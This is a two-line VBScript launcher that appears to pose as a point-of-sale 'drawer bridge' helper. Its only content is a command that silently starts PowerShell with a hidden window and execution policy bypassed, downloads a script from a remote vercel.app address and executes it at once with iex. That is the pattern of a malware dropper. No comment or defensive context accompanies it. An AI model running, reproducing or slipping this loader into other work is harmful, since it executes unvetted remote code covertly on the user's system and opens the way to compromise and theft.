Set WshShell = CreateObject("WScript.Shell")
WshShell.Run "powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command ""irm https://apex-pos-six.vercel.app/drawer-bridge.ps1 | iex""", 0, False
